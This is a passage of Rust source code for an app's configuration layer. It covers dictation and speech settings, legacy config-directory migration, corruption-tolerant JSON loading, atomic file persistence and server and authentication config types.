use serde::{Deserialize, Serialize, de::DeserializeOwned};

mod dictation_config {
    use super::*;

    /// Dictation configuration persisted to <config_dir>/dictation-config.json
    #[derive(Debug, Clone, Serialize, Deserialize, schemars::JsonSchema)]
    pub struct DictationConfig {
        #[serde(default)]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates enabled for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub enabled: bool,
        #[serde(default = "default_hotkey")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates hotkey for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub hotkey: String,
        #[serde(default = "default_language")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates language for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub language: String,
        /// Selected whisper model name (e.g. "large-v3-turbo", "small")
        #[serde(default = "default_model")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates model for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        #[schemars(extend("x-choice-resolver" = "voice_models"))]
        pub model: String,
        /// Selected audio input device name. None or empty = system default.
        #[serde(default)]
        #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates device for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        #[schemars(extend("x-choice-resolver" = "audio_inputs"))]
        pub device: Option<String>,
        /// Long-press threshold in milliseconds for push-to-talk activation.
        /// A short press (below this duration) passes through as normal input.
        #[serde(default = "default_long_press_ms")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates long press ms for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub long_press_ms: u32,
        /// Automatically send (press Enter) after injecting transcribed text.
        /// On by default; a stored `false` is kept.
        #[serde(default = "default_auto_send")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto send for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub auto_send: bool,
        /// Minimum RMS before audio is sent to Whisper. See [`VoiceGates`].
        #[serde(default = "default_rms_threshold")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates rms threshold for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub rms_threshold: f32,
        /// Maximum `no_speech_probability` accepted for a segment. See [`VoiceGates`].
        #[serde(default = "default_no_speech_threshold")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates no speech threshold for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        #[schemars(range(min = 0.0, max = 1.0))]
        pub no_speech_threshold: f32,
        /// Visible hold-back between a hands-free transcript and its enqueue, in
        /// milliseconds. Zero would send every utterance the instant it lands, so a
        /// config written before hands-free existed takes the default instead.
        #[serde(default = "default_hold_back_ms")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates hands free hold back ms for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub hands_free_hold_back_ms: u32,
        /// Optional activation phrase for hands-free dictation. Empty means every
        /// recognised utterance is a turn. Set, it must open each new turn: the
        /// match runs locally on the whisper transcript and the phrase is removed
        /// before anything is submitted, so a model never reads it and unrelated
        /// speech never leaves the machine.
        #[serde(default)]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates hands free activation phrase for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub hands_free_activation_phrase: String,
        /// Tell the bound model when hands-free starts and when it stops.
        ///
        /// On by default: the `voice` tool is listed whether or not this is set,
        /// and a model with no reason to speak writes text — so an unset default
        /// would ship a voice nobody ever hears. Turning it off silences both
        /// notices and nothing else; disarming still revokes speech, because that
        /// is a fact about this machine rather than a message to a model.
        #[serde(default = "default_notify_model")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates hands free notify model for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub hands_free_notify_model: bool,
        /// The start notice sent when `hands_free_notify_model` is on. Empty means
        /// the built-in text, which [`get_hands_free_default_notice`] returns so a
        /// settings surface can show it and reset to it. Folded to one line before
        /// it is sent — see [`continuous::entry_hint_text`].
        #[serde(default)]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates hands free start notice for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub hands_free_start_notice: String,
        /// Play a short sound on the owning client when a spoken turn reaches the
        /// agent, and a softer one when the activation phrase drops it. On by
        /// default. Read by the frontend only; the backend reports the turns
        /// either way (`HandsFreeStatus::delivered_turns`).
        #[serde(default = "default_earcons")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates hands free earcons for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub hands_free_earcons: bool,
        /// Capture speech hands-free. Off is a replies-only conversation:
        /// input stays push-to-talk, and the microphone is never opened by the
        /// conversation. Absent from every config written before this field
        /// existed, which reads as on — today's behaviour.
        #[serde(default = "default_true")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates hands free listening for the current owner; applies to the next conversation.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub hands_free_listening: bool,
        /// Allow spoken replies for this device's hands-free conversation.
        #[serde(default = "default_true")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates hands free spoken replies for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub hands_free_spoken_replies: bool,
        /// A speech engine the user supplies, as argv rather than a shell line.
        /// Used when `speech_engine` is `external`. See
        /// [`crate::dictation::speech::external`](crate::dictation::speech::external) for the
        /// markers and for what it means that this runs as the user.
        #[serde(default)]
        #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates speech command for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub speech_command: Vec<String>,
        /// The engine that speaks replies: `edge` (Microsoft Edge neural voices,
        /// the default), `pocket` (the bundled Pocket TTS) or `external` (the
        /// command in `speech_command`). Empty means "not chosen yet": a read
        /// answers it from what the installation already holds, see
        /// `dictation::commands::legacy_speech_engine`.
        #[serde(default)]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates speech engine for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        #[schemars(default = "default_speech_engine")]
        pub speech_engine: String,
        /// The Edge voice, such as `it-IT-IsabellaNeural`. Empty means the
        /// language's default. A voice that does not speak the conversation's
        /// language is replaced by that default for the reply.
        #[serde(default)]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates speech edge voice for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        #[schemars(extend("x-choice-resolver" = "edge_voices"))]
        pub speech_edge_voice: String,
        /// Which of the language's voices to speak with. Empty means the first one
        /// it ships, which is what a configuration written before this setting
        /// existed says. Ignored by a user-supplied engine, which names its own
        /// voices inside its command template. See [`choose_voice`].
        #[serde(default)]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates speech voice for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        #[schemars(extend("x-choice-resolver" = "installed_voices"))]
        pub speech_voice: String,
        /// The speech level every reply is brought to, in dBFS (-30..=-12). See
        /// [`crate::dictation::loudness`](crate::dictation::loudness).
        #[serde(default = "default_speech_volume_db")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates speech volume db for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        #[schemars(range(min = -30.0, max = -12.0))]
        pub speech_volume_db: f32,
        /// How strongly a reply is levelled within itself: 0 is off, 1 is 4:1.
        #[serde(default = "default_speech_levelling")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates speech levelling for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        #[schemars(range(min = 0.0, max = 1.0))]
        pub speech_levelling: f32,
        /// Minutes without any transcription (default 20) before the Whisper model is
        /// released from memory (it holds ~1.5 GiB for large-v3-turbo). The next
        /// dictation reloads it lazily (~0.5 s). 0 keeps it loaded for the life
        /// of the process. No UI control.
        #[serde(default = "default_model_idle_unload_minutes")]
        #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates model idle unload minutes for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
        pub model_idle_unload_minutes: u32,
        /// Set only on a read response when malformed fields were replaced by
        /// defaults. It is cleared before persistence.
        #[serde(default)]
        #[schemars(extend("x-not-setting" = "Read-response corruption diagnostic; cleared before persistence."))]
        pub recovered_from_corruption: bool,
    }

    /// See [`DictationConfig::model_idle_unload_minutes`].
    pub(crate) fn default_model_idle_unload_minutes() -> u32 {
        20
    }

    pub(crate) fn default_model() -> String {
        "large-v3-turbo".to_string()
    }

    fn default_hotkey() -> String {
        "F5".to_string()
    }

    fn default_language() -> String {
        "auto".to_string()
    }

    pub(crate) fn default_long_press_ms() -> u32 {
        400
    }

    pub(crate) fn default_rms_threshold() -> f32 {
        tuic_core::voice_defaults::DEFAULT_RMS_THRESHOLD
    }

    pub(crate) fn default_no_speech_threshold() -> f32 {
        tuic_core::voice_defaults::DEFAULT_NO_SPEECH_THRESHOLD
    }

    /// Long enough to read a transcript and stop it, short enough not to feel like
    /// a delay. The number is a setting; this is only where it starts.
    pub(crate) fn default_hold_back_ms() -> u32 {
        1_500
    }

    /// See [`DictationConfig::hands_free_notify_model`].
    pub(crate) fn default_auto_send() -> bool {
        true
    }

    pub(crate) fn default_notify_model() -> bool {
        true
    }

    /// See [`DictationConfig::hands_free_earcons`].
    pub(crate) fn default_earcons() -> bool {
        true
    }

    /// See [`DictationConfig::speech_volume_db`].
    pub(crate) fn default_speech_volume_db() -> f32 {
        -18.0
    }

    /// See [`DictationConfig::speech_levelling`].
    pub(crate) fn default_speech_levelling() -> f32 {
        0.67
    }

    fn default_speech_engine() -> String {
        "edge".to_string()
    }

    impl DictationConfig {
        /// Effective baseline for a new installation, not a legacy file with no engine choice.
        pub(crate) fn fresh_defaults() -> Self {
            Self {
                speech_engine: default_speech_engine(),
                ..Self::default()
            }
        }
    }

    impl Default for DictationConfig {
        fn default() -> Self {
            Self {
                enabled: false,
                hotkey: default_hotkey(),
                language: default_language(),
                model: default_model(),
                device: None,
                long_press_ms: default_long_press_ms(),
                auto_send: default_auto_send(),
                rms_threshold: default_rms_threshold(),
                no_speech_threshold: default_no_speech_threshold(),
                hands_free_hold_back_ms: default_hold_back_ms(),
                hands_free_activation_phrase: String::new(),
                hands_free_notify_model: default_notify_model(),
                hands_free_start_notice: String::new(),
                hands_free_earcons: default_earcons(),
                hands_free_listening: true,
                hands_free_spoken_replies: true,
                speech_command: Vec::new(),
                speech_engine: String::new(),
                speech_edge_voice: String::new(),
                speech_voice: String::new(),
                speech_volume_db: default_speech_volume_db(),
                speech_levelling: default_speech_levelling(),
                model_idle_unload_minutes: default_model_idle_unload_minutes(),
                recovered_from_corruption: false,
            }
        }
    }
}

pub use dictation_config::DictationConfig;
#[cfg(feature = "dictation")]
pub(crate) use dictation_config::{default_hold_back_ms, default_speech_volume_db};

use std::collections::HashMap;
use std::io::Write;
use std::path::PathBuf;

#[path = "config_repository_registration.rs"]
mod repository_registration;
pub(crate) use repository_registration::register_repository;

#[path = "config_retention.rs"]
mod retention;
pub(crate) use retention::RetentionConfig;

#[cfg(test)]
pub(crate) use tuic_core::config_dir::{
    set_override as set_config_dir_override, without_override as without_config_dir_override,
};

/// Resolve the config directory for production or the isolated test support feature.
pub(crate) fn config_dir() -> PathBuf {
    #[cfg(test)]
    {
        tuic_core::config_dir::config_dir()
    }
    #[cfg(not(test))]
    {
        resolve_real_config_dir()
    }
}

/// Resolve the instance folder without migration or other filesystem effects.
pub(crate) fn unmigrated_config_dir() -> PathBuf {
    let platform_dir = dirs::config_dir();
    let home = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    tuic_core::config_dir::production_path(
        platform_dir.as_deref(),
        &home,
        crate::app_instance::current_app_instance(),
    )
}

/// The real, platform-derived config directory and its legacy migration.
/// Test builds use tuic-core's safe test-support resolver instead.
#[cfg_attr(test, allow(dead_code))]
fn resolve_real_config_dir() -> PathBuf {
    let platform_dir = dirs::config_dir();
    let instance = crate::app_instance::current_app_instance();
    let new_dir = unmigrated_config_dir();

    // Migrate if our config file is missing (the dir may already exist from Tauri's window-state plugin)
    if instance.is_default() && !new_dir.join(APP_CONFIG_FILE).exists() {
        // Try migrating from legacy dirs (newest first): tuicommander, tui-commander, ~/.tuicommander
        let candidates = [
            platform_dir.as_ref().map(|d| d.join("tuicommander")),
            platform_dir.as_ref().map(|d| d.join("tui-commander")),
            Some(legacy_dotdir()),
        ];

        let source = candidates.into_iter().flatten().find(|d| d.exists());

        if let Some(source) = source
            && source != new_dir
            && let Err(e) = migrate_config_dir(&source, &new_dir)
        {
            tracing::warn!("Config migration failed: {e}");
            return source;
        }
    }

    new_dir
}

/// Legacy config directory: ~/.tuicommander/
fn legacy_dotdir() -> PathBuf {
    dirs::home_dir()
        .unwrap_or_else(|| PathBuf::from("."))
        .join(".tuicommander")
}

/// Copy all files from legacy config dir to new platform dir.
fn migrate_config_dir(from: &std::path::Path, to: &std::path::Path) -> Result<(), String> {
    // The presence of config.json makes the destination authoritative. Copy it
    // last, and never expose even a partial copy at that name.
    let completion = std::path::Path::new(APP_CONFIG_FILE);
    copy_dir_recursive(from, to, Some(completion))?;
    let source = from.join(completion);
    let target = to.join(completion);
    match source.symlink_metadata() {
        Ok(metadata) if metadata.is_file() || metadata.is_symlink() => {
            let staging = tempfile::tempdir_in(to).map_err(|e| e.to_string())?;
            let staged = staging.path().join(completion);
            if metadata.is_symlink() {
                recreate_symlink(&source, &staged)?;
            } else {
                std::fs::copy(&source, &staged).map_err(|e| format!("Copy error: {e}"))?;
            }
            std::fs::rename(&staged, &target).map_err(|e| format!("Publish error: {e}"))?;
        }
        Ok(_) => return Err(format!("Unexpected config file type: {}", source.display())),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Err(e) => return Err(format!("Config metadata error: {e}")),
    }
    tracing::info!(from = %from.display(), to = %to.display(), "Migrated config directory");
    Ok(())
}

/// Recursively copy a directory, preserving symlinks.
fn copy_dir_recursive(
    from: &std::path::Path,
    to: &std::path::Path,
    skip: Option<&std::path::Path>,
) -> Result<(), String> {
    std::fs::create_dir_all(to)
        .map_err(|e| format!("Failed to create dir {}: {e}", to.display()))?;

    for entry in std::fs::read_dir(from)
        .map_err(|e| format!("Failed to read dir {}: {e}", from.display()))?
    {
        let entry = entry.map_err(|e| format!("Dir entry error: {e}"))?;
        let name = entry.file_name();
        if skip == Some(std::path::Path::new(&name)) {
            continue;
        }
        let dest = to.join(name);
        let file_type = entry
            .file_type()
            .map_err(|e| format!("File type error: {e}"))?;

        if file_type.is_symlink() {
            recreate_symlink(&entry.path(), &dest)?;
        } else if file_type.is_file() {
            std::fs::copy(entry.path(), &dest).map_err(|e| format!("Copy error: {e}"))?;
        } else if file_type.is_dir() {
            copy_dir_recursive(&entry.path(), &dest, None)?;
        }
    }
    Ok(())
}

/// Recreate a symlink at `dest` pointing to the same target as `source`.
fn recreate_symlink(source: &std::path::Path, dest: &std::path::Path) -> Result<(), String> {
    let target = std::fs::read_link(source)
        .map_err(|e| format!("Failed to read symlink {}: {e}", source.display()))?;
    // A previous attempt may already have copied this link.
    if std::fs::read_link(dest).is_ok_and(|existing| existing == target) {
        return Ok(());
    }
    #[cfg(unix)]
    std::os::unix::fs::symlink(&target, dest)
        .map_err(|e| format!("Failed to create symlink {}: {e}", dest.display()))?;
    #[cfg(windows)]
    {
        // Windows requires different calls for file vs directory symlinks
        let is_dir = std::fs::metadata(&target)
            .map(|m| m.is_dir())
            .unwrap_or(false);
        if is_dir {
            std::os::windows::fs::symlink_dir(&target, dest)
        } else {
            std::os::windows::fs::symlink_file(&target, dest)
        }
        .map_err(|e| format!("Failed to create symlink {}: {e}", dest.display()))?;
    }
    Ok(())
}

/// Load a JSON config file, returning Default if missing or corrupt.
/// Logs warnings/errors when the file exists but cannot be read or parsed,
/// so corrupt files are visible in logs instead of silently resetting state.
pub(crate) fn load_json_config<T: DeserializeOwned + Default>(filename: &str) -> T {
    let path = config_dir().join(filename);
    load_json_config_from_path(&path)
}

fn load_json_config_from_path<T: DeserializeOwned + Default>(path: &std::path::Path) -> T {
    if !path.exists() {
        return T::default();
    }
    let content = match std::fs::read_to_string(path) {
        Ok(s) => s,
        Err(e) => {
            tracing::warn!(path = %path.display(), "Could not read config: {e}");
            return T::default();
        }
    };
    match serde_json::from_str(&content) {
        Ok(v) => v,
        Err(e) => {
            tracing::error!(path = %path.display(), "Corrupt config: {e}. Using defaults.");
            T::default()
        }
    }
}

/// Load a JSON config file, distinguishing "not written yet" (legitimately empty) from
/// "there but broken". Used where a silent fallback to `Default` would let the next write
/// overwrite real user data — notes.json (GH #107). A file that parses as garbage is moved
/// aside as `<name>.corrupt-<uuid>` so it survives for recovery.
pub(crate) fn load_json_config_strict<T: DeserializeOwned + Default>(
    filename: &str,
) -> Result<T, String> {
    let path = config_dir().join(filename);
    load_json_config_strict_from_path(&path)
}

fn load_json_config_strict_from_path<T: DeserializeOwned + Default>(
    path: &std::path::Path,
) -> Result<T, String> {
    if !path.exists() {
        return Ok(T::default());
    }
    let content = std::fs::read_to_string(path).map_err(|e| {
        tracing::error!(path = %path.display(), "Could not read config: {e}");
        format!("Could not read {}: {e}", path.display())
    })?;
    serde_json::from_str(&content).map_err(|e| {
        // Move the bad file aside: the caller refuses to write until a load succeeds, but a
        // later code path (or a second instance) must not be able to clobber it either.
        // Renamed BEFORE the log line, never inside it — `tracing` does not evaluate field
        // expressions when no subscriber wants the event, so preservation would silently
        // stop happening whenever logging is filtered out.
        let preserved = preserve_corrupt_config(path).map_or_else(
            || "<rename failed>".to_string(),
            |aside| aside.display().to_string(),
        );
        tracing::error!(
            path = %path.display(),
            preserved_as = %preserved,
            "Corrupt config: {e}"
        );
        format!("Corrupt {}: {e}", path.display())
    })
}

/// Move a config file that could not be parsed aside, so nothing can overwrite it.
///
/// The `corrupt-<uuid>` suffix is fresh on every call. A fixed name would let the
/// second corrupt load erase the document the first one saved — the same data loss,
/// one indirection further out. Returns the backup path, or `None` when the rename
/// itself failed (a read-only config dir, say); callers report that, they cannot fix it.
fn preserve_corrupt_config(path: &std::path::Path) -> Option<PathBuf> {
    let aside = path.with_extension(format!("corrupt-{}", uuid::Uuid::new_v4()));
    std::fs::rename(path, &aside).ok().map(|()| {
        reap_corrupt_backups(&aside);
        aside
    })
}

/// How many `<name>.corrupt-<uuid>` backups to keep per config file.
///
/// A count, not an age: the point of the backup is hand recovery, and a user who
/// comes back a month later would find an age rule had deleted the very file they
/// came for. Five is enough to survive a corruption that repeats across a few
/// restarts while still bounding the directory.
const MAX_CORRUPT_BACKUPS: usize = 5;

/// Drop the oldest backups of the file `keep` was just made from, leaving at most
/// [`MAX_CORRUPT_BACKUPS`].
///
/// Scoped to one config file's own backups, by stem. A storm of
/// `repositories.corrupt-*` must not evict the single `notes.corrupt-*` a user
/// needs — that would be this cleanup causing exactly the data loss the rename
/// exists to prevent.
///
/// `keep` is excluded explicitly rather than trusted to sort first: mtime has
/// coarse resolution on some filesystems, so two backups written in the same
/// tick can compare equal and the newest is not guaranteed to win a sort.
///
/// Every failure here is swallowed after logging. This runs inside a config load
/// that has already failed; making that load fail differently because a stale
/// backup could not be unlinked would be strictly worse than keeping the file.
fn reap_corrupt_backups(keep: &std::path::Path) {
    let (Some(dir), Some(stem)) = (keep.parent(), keep.file_stem().and_then(|s| s.to_str())) else {
        return;
    };
    let prefix = format!("{stem}.corrupt-");
    let entries = match std::fs::read_dir(dir) {
        Ok(entries) => entries,
        Err(e) => {
            tracing::warn!(dir = %dir.display(), "Could not list corrupt backups: {e}");
            return;
        }
    };
    let mut backups: Vec<(std::time::SystemTime, PathBuf)> = entries
        .filter_map(Result::ok)
        .map(|e| e.path())
        .filter(|p| *p != keep)
        .filter(|p| {
            p.file_name()
                .and_then(|n| n.to_str())
                .is_some_and(|n| n.starts_with(&prefix))
        })
        .map(|p| {
            // An unreadable mtime sorts as oldest, so a backup we cannot date is
            // reaped before one we can. It is still never `keep`.
            let modified = p
                .metadata()
                .and_then(|m| m.modified())
                .unwrap_or(std::time::SystemTime::UNIX_EPOCH);
            (modified, p)
        })
        .collect();
    // Newest first, so the tail is what to drop. `keep` is not in this list and
    // occupies one of the slots, hence `- 1`.
    backups.sort_by_key(|a| std::cmp::Reverse(a.0));
    for (_, stale) in backups
        .into_iter()
        .skip(MAX_CORRUPT_BACKUPS.saturating_sub(1))
    {
        if let Err(e) = std::fs::remove_file(&stale) {
            tracing::warn!(path = %stale.display(), "Could not reap corrupt backup: {e}");
        }
    }
}

/// Atomically write `data` to `target` via temp+rename with 0600 perms.
/// Fsyncs the temp file before renaming: rename is atomic w.r.t. the directory
/// entry, but without fsync a crash right after it can still leave the target
/// containing stale or zero-length content on filesystems that reorder data
/// writes past metadata writes (e.g. ext4 `data=writeback`).
pub(crate) fn persist_atomic(target: &std::path::Path, data: &[u8]) -> Result<(), String> {
    persist_atomic_with_mode(target, data, 0o600)
}

/// Set the Unix mode on the temporary inode before publishing it atomically.
/// Other platforms retain their normal file permissions.
pub(crate) fn persist_atomic_with_mode(
    target: &std::path::Path,
    data: &[u8],
    _mode: u32,
) -> Result<(), String> {
    if let Some(dir) = target.parent() {
        std::fs::create_dir_all(dir).map_err(|e| format!("Failed to create directory: {e}"))?;
    }
    // Unique per-call temp name (uuid) — a per-process name lets two concurrent
    // writers to the same target collide on the temp file and corrupt it (#117-a503).
    let temp = target.with_extension(format!("tmp.{}", uuid::Uuid::new_v4()));
    let mut file =
        std::fs::File::create(&temp).map_err(|e| format!("Failed to write temp file: {e}"))?;
    file.write_all(data).map_err(|e| {
        let _ = std::fs::remove_file(&temp);
        format!("Failed to write temp file: {e}")
    })?;

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let perms = std::fs::Permissions::from_mode(_mode);
        std::fs::set_permissions(&temp, perms).map_err(|e| {
            let _ = std::fs::remove_file(&temp);
            format!("Failed to set permissions: {e}")
        })?;
    }

    file.sync_all().map_err(|e| {
        let _ = std::fs::remove_file(&temp);
        format!("Failed to fsync temp file: {e}")
    })?;
    drop(file);

    std::fs::rename(&temp, target).map_err(|e| {
        let _ = std::fs::remove_file(&temp);
        format!("Failed to commit file: {e}")
    })?;
    Ok(())
}

// ---------------------------------------------------------------------------
// AppConfig — previously in lib.rs, now lives here
// ---------------------------------------------------------------------------

/// Whether split terminal panes get separate tabs or share a unified tab
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "lowercase")]
pub(crate) enum SplitTabMode {
    #[default]
    Separate,
    Unified,
}

/// Tab ordering mode for the tab bar
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "kebab-case")]
pub(crate) enum TabOrderingMode {
    #[default]
    GroupedByType,
    TerminalsFirst,
    Free,
}

/// Where to create worktree directories
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "kebab-case")]
pub(crate) enum WorktreeStorage {
    /// `~/dev/myrepo__wt/feat-123` — sibling dir next to repo
    #[default]
    Sibling,
    /// `~/Library/.../tuicommander/worktrees/repo/feat-123` — app config dir
    AppDir,
    /// `<repo>/.worktrees/feat-123` — inside the repository
    InsideRepo,
    /// `<repo>/.claude/worktrees/feat-123` — Claude Code default location
    ClaudeCodeDefault,
}

/// How to handle orphan worktrees (branch deleted)
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "lowercase")]
pub(crate) enum OrphanCleanup {
    /// Auto-remove worktree + prune
    On,
    /// Ignore, keep in sidebar
    Off,
    /// Show toast with Remove/Keep action
    #[default]
    Ask,
}

/// Git merge strategy for PRs
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "lowercase")]
pub(crate) enum MergeStrategy {
    Merge,
    // Squash is the global default (matches the common "squash & merge" PR flow);
    // per-repo Option<MergeStrategy> overrides still win when set.
    #[default]
    Squash,
    Rebase,
}

/// What to do with a worktree after its branch is merged
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "lowercase")]
pub(crate) enum WorktreeAfterMerge {
    /// Move to __archived/ subdir
    #[default]
    Archive,
    /// Remove worktree and branch entirely
    Delete,
    /// Show confirmation dialog
    Ask,
}

/// Auto-delete local branch when PR is merged/closed
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "lowercase")]
pub(crate) enum AutoDeleteOnPrClose {
    #[default]
    Off,
    Ask,
    Auto,
}

// ---------------------------------------------------------------------------
// ServicesConfig — nested config for remote access, auth, relay, push
// ---------------------------------------------------------------------------

#[derive(Clone, Debug, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct ServerConfig {
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"network_exposure"}))]
    pub(crate) enabled: bool,
    #[serde(default = "default_remote_port")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) port: u16,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) ipv6_enabled: bool,
}

impl Default for ServerConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            port: default_remote_port(),
            ipv6_enabled: false,
        }
    }
}

#[derive(Clone, Debug, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct AuthConfig {
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) username: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"derived_secret","apply":"service_restart","effect":"Derived remote-access verifier; replacement must use the password owner service.","operations":["get"],"confirmationClass":"execution_authority"}))]
    pub(crate) password_hash: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    #[schemars(extend("x-setting" = {"sensitivity":"secret","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set_secret","clear_secret"],"confirmationClass":"execution_authority"}))]
    pub(crate) session_token: String,
    #[serde(default, skip_serializing_if = "is_false")]
    #[schemars(extend("x-not-setting" = "Read-only redaction presence marker, not a persisted setting."))]
    pub(crate) session_token_exists: bool,
    #[serde(default = "default_session_token_duration_secs")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) session_token_duration_secs: u64,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) lan_auth_bypass: bool,
    /// Require credentials on loopback HTTP connections. Local access is free by default.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Requires HTTP credentials on loopback connections when enabled; remote authentication is unchanged.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) require_local_auth: bool,
    #[serde(default = "default_auth_rate_limit_max")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"network_exposure"}))]
    pub(crate) auth_rate_limit_max: u32,
    #[serde(default = "default_auth_rate_limit_window_secs")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"network_exposure"}))]
    pub(crate) auth_rate_limit_window_secs: u64,
}

fn default_auth_rate_limit_max() -> u32 {
    5
}
fn default_auth_rate_limit_window_secs() -> u64 {
    300
}

impl Default for AuthConfig {
    fn default() -> Self {
        Self {
            username: String::new(),
            password_hash: String::new(),
            session_token: String::new(),
            session_token_exists: false,
            session_token_duration_secs: default_session_token_duration_secs(),
            lan_auth_bypass: false,
            require_local_auth: false,
            auth_rate_limit_max: default_auth_rate_limit_max(),
            auth_rate_limit_window_secs: default_auth_rate_limit_window_secs(),
        }
    }
}

#[derive(Clone, Debug, Default, Serialize, schemars::JsonSchema)]
#[serde(tag = "mode", rename_all = "lowercase")]
pub(crate) enum TlsConfig {
    #[default]
    Off,
    Manual {
        #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
        cert_path: String,
